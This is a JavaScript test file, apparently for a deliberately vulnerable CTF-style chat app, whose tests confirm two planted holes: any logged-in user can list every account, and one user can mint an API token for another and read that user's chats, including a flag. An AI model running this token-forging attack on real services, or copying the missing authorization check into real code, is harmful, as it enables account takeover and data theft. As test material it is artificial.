import { describe, it, expect } from 'vitest';
import request from 'supertest';
import { buildHarness, registerAndLogin, auth } from './helpers/harness.js';

describe('V3 — user enumeration and IDOR token issuance', () => {
  it('exposes every user to any authenticated caller', async () => {
    const { app } = buildHarness();
    const aliceToken = await registerAndLogin(request(app), 'alice');
    await registerAndLogin(request(app), 'victim');

    const res = await request(app).get('/api/users').set(auth(aliceToken));
    expect(res.status).toBe(200);
    const names = res.body.users.map((u) => u.username);
    expect(names).toContain('alice');
    expect(names).toContain('victim');
  });

  it('lets one user mint an API token for another and read their chats', async () => {
    const { app, store } = buildHarness();
    const aliceToken = await registerAndLogin(request(app), 'alice');
    const victimToken = await registerAndLogin(request(app), 'victim');

    const flag = 'ZABLUZH{idor_is_fun_000000000000}';
    const chat = await request(app).post('/api/chats').set(auth(victimToken)).send({ title: 'victim chat' });
    await request(app)
      .post(`/api/chats/${chat.body.chat.id}/messages`)
      .set(auth(victimToken))
      .send({ content: flag });

    const victim = await store.findUserByUsername('victim');

    const minted = await request(app)
      .post(`/api/users/${victim.id}/tokens`)
      .set(auth(aliceToken))
      .send({ name: 'pwn' });
    expect(minted.status).toBe(201);
    expect(minted.body.user_id).toBe(victim.id);

    const forged = minted.body.token;
    const victimChats = await request(app).get('/api/chats').set(auth(forged));
    expect(victimChats.status).toBe(200);
    expect(victimChats.body.chats.length).toBeGreaterThanOrEqual(1);

    const read = await request(app)
      .get(`/api/chats/${chat.body.chat.id}`)
      .set(auth(forged));
    expect(read.status).toBe(200);
    expect(read.body.messages.some((m) => m.content.includes(flag))).toBe(true);
  });
});
